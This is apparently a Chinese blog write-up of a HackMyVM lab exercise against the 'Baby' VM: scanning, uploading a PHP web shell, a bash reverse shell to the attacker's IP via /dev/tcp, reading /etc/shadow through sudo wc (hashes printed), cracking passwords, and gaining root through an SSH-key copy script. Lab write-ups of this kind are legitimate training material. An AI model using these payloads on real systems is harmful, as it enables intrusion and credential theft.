+++
date = '2026-12-26T16:34:04+08:00'
draft = false
title = '[HMV]Baby渗透记录'
tags = ['渗透','HackMyVM']
categories = ["靶机渗透"]
+++

![](https://hackmyvm.eu/static/images/vm/baby.png)

## 主机发现&端口扫描

攻击机IP: 192.168.100.51  
靶机IP: 192.168.100.101

```shell
┌──(kali㉿kali)-[~/baby]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 192.168.100.51

Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
192.168.100.101 08:00:27:34:16:ec       PCS Systemtechnik GmbH
192.168.100.202 d0:65:78:4c:15:bc       (Unknown)
192.168.100.205 66:60:15:aa:44:28       (Unknown: locally administered)

3 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.955 seconds (130.95 hosts/sec). 3 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/baby]
└─$ nmap -Pn -sT --min-rate 10000 -p- 192.168.100.101       
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-26 16:49 +0800
Nmap scan report for 192.168.100.101
Host is up (0.00012s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 1.93 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/baby]
└─$ nmap -Pn -sTVC -O -p22,80,1 192.168.100.101
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-26 16:50 +0800
Nmap scan report for 192.168.100.101
Host is up (0.00038s latency).

PORT   STATE  SERVICE VERSION
1/tcp  closed tcpmux
22/tcp open   ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey:
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp open   http    Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
MAC Address: 08:00:27:34:16:EC (Oracle VirtualBox virtual NIC)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/26%OT=22%CT=1%CU=34699%PV=Y%DS=1%DC=D%G=Y%M=080027
OS:%TM=6B2F7FD8%P=x86_64-pc-linux-gnu)SEQ(SP=101%GCD=1%ISR=109%TI=Z%CI=Z%II
OS:=I%TS=A)SEQ(SP=101%GCD=1%ISR=10B%TI=Z%CI=Z%TS=A)SEQ(SP=103%GCD=1%ISR=10B
OS:%TI=Z%CI=Z%TS=A)SEQ(SP=106%GCD=1%ISR=10C%TI=Z%CI=Z%TS=A)SEQ(SP=FE%GCD=1%
OS:ISR=104%TI=Z%CI=Z%TS=A)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT11NW7
OS:%O4=M5B4ST11NW7%O5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W
OS:4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M5B4NNSNW7%CC=Y%Q=)T1(
OS:R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S
OS:=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1
OS:C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%DF=Y
OS:%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%
OS:RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.85 seconds
```

漏洞扫描

```shell
┌──(kali㉿kali)-[~/baby]
└─$ nmap -Pn --script=vuln -p22,80 192.168.100.101
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-26 16:51 +0800
Nmap scan report for 192.168.100.101
Host is up (0.00039s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-vuln-cve2017-1001000: ERROR: Script execution failed (use -d to debug)
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-sql-injection: ERROR: Script execution failed (use -d to debug)
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=192.168.100.101
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://192.168.100.101:80/
|     Form id: mkdir
|     Form action: ?
|
|     Path: http://192.168.100.101:80/?
|     Form id: mkdir
|_    Form action: ?
MAC Address: 08:00:27:34:16:EC (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 31.43 seconds
```

## Web渗透

浏览器访问80端口, 发现文件上传功能

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/baby/80.avif)

靶机前端引用了`http://ajax.googleapis.com/ajax/libs/jquery/1.8.2/jquery.min.js`, 有时国内无法访问导致显示异常, 此时可以抓包并将src换成国内的CDN, 比如`https://libs.baidu.com/jquery/1.8.2/jquery.min.js`

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/baby/%E6%9B%B4%E6%8D%A2cdn.avif)

上传一句话木马

```php
<?php system($_GET['cmd']);?>
```

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/baby/%E4%B8%8A%E4%BC%A0%E4%B8%80%E5%8F%A5%E8%AF%9D%E6%9C%A8%E9%A9%AC.avif)

访问`http://192.168.100.101/shell.php?cmd=id`, 成功RCE

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/baby/RCE.avif)

攻击机开启监听, 访问`http://192.168.100.101/shell.php?cmd=bash+-c+%22bash+-i+%3E%26%2Fdev%2Ftcp%2F192.168.100.51%2F4444+0%3E%261%22`即可获得shell

```shell
┌──(kali㉿kali)-[~/baby]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
ls
connect to [192.168.100.51] from (UNKNOWN) [192.168.100.101] 35076
bash: cannot set terminal process group (405): Inappropriate ioctl for device
bash: no job control in this shell
www-data@Baby:/var/www/html$ ls
index.php
shell.php
www-data@Baby:/var/www/html$ whoami
whoami
www-data
```

## 权限提升

### wc读取shadow

查看所有具有bash环境的用户

```shell
www-data@Baby:/home$ grep -v nologin /etc/passwd
grep -v nologin /etc/passwd
root:x:0:0:root:/root:/bin/bash
sync:x:4:65534:sync:/bin:/bin/sync
welcome:x:1000:1000:,,,:/home/welcome:/bin/bash
aaa:x:1001:1001:pa**wd -> root:/home/aaa:/bin/bash
bbb:x:1002:1002:,,,:/home/bbb:/bin/bash
ccc:x:1003:1003:,,,:/home/ccc:/bin/bash
```

注意到用户`aaa`的注释`pa**wd -> root`, 尝试用`root`作为密码切换用户

```shell
www-data@Baby:/home$ su aaa
su aaa
Password: root
whoami
aaa
bash -i
bash: cannot set terminal process group (405): Inappropriate ioctl for device
bash: no job control in this shell
aaa@Baby:/home$
```

来到家目录, 没有发现user.txt

```shell
aaa@Baby:/home$ cd ~;ls -a
cd ~;ls -a
.
..
.bash_logout
.bashrc
.profile
```

sudo -l, 发现可以无密码以root身份执行wc

```shell
aaa@Baby:/home$ sudo -l
sudo -l
Matching Defaults entries for aaa on Baby:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User aaa may run the following commands on Baby:
    (ALL) NOPASSWD: /usr/bin/wc
```

使用wc读取shadow

```shell
aaa@Baby:/home$ sudo wc --files0-from /etc/shadow
sudo wc --files0-from /etc/shadow
wc: 'root:$6$ePAhWE/j6QGfTWM3$Dn1vzbctoIv32MS89goS8Glk1h4W7ftIczomZ20dSGxrQq5ilIQyy2Y4wyQ4uw6F4O0IpgBfe0i8vE3/LQzLi/:20373:0:99999:7:::'$'\n''daemon:*:20166:0:99999:7:::'$'\n''bin:*:20166:0:99999:7:::'$'\n''sys:*:20166:0:99999:7:::'$'\n''sync:*:20166:0:99999:7:::'$'\n''games:*:20166:0:99999:7:::'$'\n''man:*:20166:0:99999:7:::'$'\n''lp:*:20166:0:99999:7:::'$'\n''mail:*:20166:0:99999:7:::'$'\n''news:*:20166:0:99999:7:::'$'\n''uucp:*:20166:0:99999:7:::'$'\n''proxy:*:20166:0:99999:7:::'$'\n''www-data:*:20166:0:99999:7:::'$'\n''backup:*:20166:0:99999:7:::'$'\n''list:*:20166:0:99999:7:::'$'\n''irc:*:20166:0:99999:7:::'$'\n''gnats:*:20166:0:99999:7:::'$'\n''nobody:*:20166:0:99999:7:::'$'\n''_apt:*:20166:0:99999:7:::'$'\n''systemd-timesync:*:20166:0:99999:7:::'$'\n''systemd-network:*:20166:0:99999:7:::'$'\n''systemd-resolve:*:20166:0:99999:7:::'$'\n''systemd-coredump:!!:20166::::::'$'\n''messagebus:*:20166:0:99999:7:::'$'\n''sshd:*:20166:0:99999:7:::'$'\n''welcome:$6$Tcl1PdHt0sKyxCmX$0BRc1xwfh2ZcKWqdX.d9QZpZfoUojWKv76BIILLM6ZbQZ9w9e8hg23fl1yFQ5heujThjKtejlddXoTmj1R2230:20190:0:99999:7:::'$'\n''aaa:$6$T0eyyrFo5fXjPVRB$w1WeM8bwmrlOoCI9Hl6ZK5OD5GufCEu.JTvq3uR7t.rKGdKZWlsbigec.RMLuXHxKMihPiIPYrBFwPrgPgpzR0:20373:0:99999:7:::'$'\n''bbb:$6$rwAiZOTGKLpC1Yo6$yeTo5f5THCRygCQcLqICyJh8UC.7eNRxFI0.Dmp995qjU/SuvJhFBHe5hD8DUj.CW/TlX5nrtYgZZox5KuOxS1:20373:0:99999:7:::'$'\n''ccc:$6$6.RbUGiv0omWNBhq$RuvFC1eOMv9L5.lX8iQtE3ACNhdUUAa/9bZnZnd01lntWURW2/Vzjl/xtQwoGOzyZ12vbBPV/IICzcTolwrwn1:20373:0:99999:7:::'$'\n': No such file or directory
```

整理一下, 得到下面的哈希

```text
root:$6$ePAhWE/j6QGfTWM3$Dn1vzbctoIv32MS89goS8Glk1h4W7ftIczomZ20dSGxrQq5ilIQyy2Y4wyQ4uw6F4O0IpgBfe0i8vE3/LQzLi/:20373:0:99999:7:::
welcome:$6$Tcl1PdHt0sKyxCmX$0BRc1xwfh2ZcKWqdX.d9QZpZfoUojWKv76BIILLM6ZbQZ9w9e8hg23fl1yFQ5heujThjKtejlddXoTmj1R2230:20190:0:99999:7:::
aaa:$6$T0eyyrFo5fXjPVRB$w1WeM8bwmrlOoCI9Hl6ZK5OD5GufCEu.JTvq3uR7t.rKGdKZWlsbigec.RMLuXHxKMihPiIPYrBFwPrgPgpzR0:20373:0:99999:7:::
bbb:$6$rwAiZOTGKLpC1Yo6$yeTo5f5THCRygCQcLqICyJh8UC.7eNRxFI0.Dmp995qjU/SuvJhFBHe5hD8DUj.CW/TlX5nrtYgZZox5KuOxS1:20373:0:99999:7:::
ccc:$6$6.RbUGiv0omWNBhq$RuvFC1eOMv9L5.lX8iQtE3ACNhdUUAa/9bZnZnd01lntWURW2/Vzjl/xtQwoGOzyZ12vbBPV/IICzcTolwrwn1:20373:0:99999:7:::
```

使用john爆破, 得到除了root以外的所有密码

```shell
root             (ccc)     
root             (aaa)     
root             (bbb)     
todd             (welcome)
```

### 用户权限探索

在bbb的家目录中发现user.txt, 但需要root权限才能读取

```shell
www-data@Baby:/home$ su bbb
su bbb
Password: root

bbb@Baby:/home$ cd ~
cd ~
bbb@Baby:~$ ls -la
ls -la
total 24
drwx------ 2 bbb  bbb  4096 Oct 12  2025 .
drwxr-xr-x 5 root root 4096 Oct 12  2025 ..
-rwx------ 1 bbb  bbb   220 Oct 12  2025 .bash_logout
-rwx------ 1 bbb  bbb  3526 Oct 12  2025 .bashrc
-rwx------ 1 bbb  bbb   807 Oct 12  2025 .profile
-rwx------ 1 root root   44 Oct 12  2025 user.txt
```

sudo -l发现可以用ls, 那我们可以看一下/root目录

```shell
bbb@Baby:~$ sudo -l
sudo -l
Matching Defaults entries for bbb on Baby:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User bbb may run the following commands on Baby:
    (ALL) NOPASSWD: /usr/bin/ls
bbb@Baby:~$ sudo ls /root -lah
sudo ls /root -lah
total 48K
drwx------  6 root root 4.0K Oct 12  2025 .
drwxr-xr-x 18 root root 4.0K Mar 18  2025 ..
lrwxrwxrwx  1 root root    9 Mar 18  2025 .bash_history -> /dev/null
-rw-r--r--  1 root root  570 Jan 31  2010 .bashrc
drwxr-xr-x  4 root root 4.0K Apr  4  2025 .cache
drwx------  3 root root 4.0K Apr  4  2025 .gnupg
drwxr-xr-x  3 root root 4.0K Mar 18  2025 .local
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r--r--  1 root root   44 Oct 12  2025 root.txt
drw-------  2 root root 4.0K Apr  4  2025 .ssh
-rw-rw-rw-  1 root root 8.6K Oct 12  2025 .viminfo
```

切换到`ccc`, sudo -l发现能运行`/opt/ccc.sh`这个脚本

```shell
bbb@Baby:~$ su ccc
su ccc
Password: root

ccc@Baby:/home/bbb$ sudo -l
sudo -l
Matching Defaults entries for ccc on Baby:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User ccc may run the following commands on Baby:
    (ALL) NOPASSWD: /opt/ccc.sh
```

该脚本只有root身份才能读取内容, 运行提示`/home/ccc/.ssh/id_rsa.pub`不存在

```shell
ccc@Baby:/home/bbb$ ls -lh /opt/ccc.sh
ls -lh /opt/ccc.sh
-rwx------ 1 root root 69 Oct 12  2025 /opt/ccc.sh
ccc@Baby:/home/bbb$ sudo /opt/ccc.sh
sudo /opt/ccc.sh
cp: cannot stat '/home/ccc/.ssh/id_rsa.pub': No such file or directory
```

我们用`ssh-keygen`生成一个, 重新运行试试

```shell
ccc@Baby:~$ ssh-keygen -f /home/ccc/.ssh/id_rsa -N ""
ssh-keygen -f /home/ccc/.ssh/id_rsa -N ""
Generating public/private rsa key pair.
Created directory '/home/ccc/.ssh'.
Your identification has been saved in /home/ccc/.ssh/id_rsa
Your public key has been saved in /home/ccc/.ssh/id_rsa.pub
The key fingerprint is:
SHA256:yNribUqv7OxxzskGWCIGFphRsLE7vULrR2A2UBdQrGU ccc@Baby
The key's randomart image is:
+---[RSA 3072]----+
|=B=++.           |
|== .E            |
|*  +             |
|.Oo .. .         |
|*o++  o S        |
|..oo.o           |
|..o =.o          |
|.. * Xo.         |
| ..oO=B          |
+----[SHA256]-----+
ccc@Baby:~$ sudo /opt/ccc.sh

```

没有任何输出

切换至`welcome`, 这个用户没有家目录, 也不能使用sudo

```shell
welcome@Baby:/home/ccc$ cd ~
cd ~
bash: cd: /home/welcome: No such file or directory
welcome@Baby:/home/ccc$ sudo -l
sudo -l
[sudo] password for welcome: todd

Sorry, user welcome may not run sudo on Baby.
```

切回`aaa`用户, 用sudo -l分别读取user.txt和root.txt

```shell
www-data@Baby:/home$ su aaa
su aaa
Password: root

aaa@Baby:/home$ sudo wc --files0-from bbb/user.txt
sudo wc --files0-from bbb/user.txt
wc: 'flag{user-b8694d827c0f13f22ed3bc610c19ec15}'$'\n': No such file or directory
aaa@Baby:/home$ sudo wc --files0-from /root/root.txt
sudo wc --files0-from /root/root.txt
wc: 'flag{root-7ed9295c3bdb1aaf2b427b64942b40fb}'$'\n': No such file or directory
```

读取之前我们发现的`/opt/ccc.sh`, 发现里面的内容是这样的:

```sh
#!/bin/bash

cp /home/ccc/.ssh/id_rsa.pub /root/.ssh/authorized_keys
```

我们之前这实际上是把ccc的ssh公钥复制到root用户, 而我们之前执行过这个脚本, 那就意味着我们可以直接通过ssh登录root了

```shell
aaa@Baby:/home$ su ccc
su ccc
Password: root

ccc@Baby:/home$ cd ~/.ssh;ls -a
cd ~/.ssh;ls -a
.  ..  id_rsa  id_rsa.pub
ccc@Baby:~/.ssh$ ssh -i id_rsa root@192.168.100.101
ssh -i id_rsa root@192.168.100.101
The authenticity of host '192.168.100.101 (192.168.100.101)' can't be established.
ECDSA key fingerprint is SHA256:IV6iZTL6D//1Ojh0d8XoSMepPgjyUfV/FpQmf3q35Hg.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
yes
Warning: Permanently added '192.168.100.101' (ECDSA) to the list of known hosts.
Linux Baby 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Sun Oct 12 03:42:24 2025 from 192.168.3.94
root@Baby:~# whoami
whoami
root
```

成功获得root权限
